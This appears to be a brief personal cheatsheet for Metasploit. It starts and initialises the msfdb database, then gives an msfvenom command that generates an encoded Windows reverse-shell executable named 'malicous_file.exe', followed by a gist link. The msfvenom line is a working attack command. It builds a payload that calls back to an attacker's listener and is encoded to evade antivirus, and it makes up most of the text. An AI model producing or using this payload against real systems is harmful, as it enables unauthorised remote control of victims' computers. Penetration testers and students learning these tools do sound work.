# start msfdb 
     msfdb init
     msfdb start
# msfvenom Cheatsheet.md

     msfvenom -p windows/shell_reverse_tcp LHOST=local_IP LPORT=443 -e x86/shikata_ga_nai -f exe -o malicous_file.exe

https://gist.github.com/ninp0/efd3f374725fba0427edfe63ca4953f1

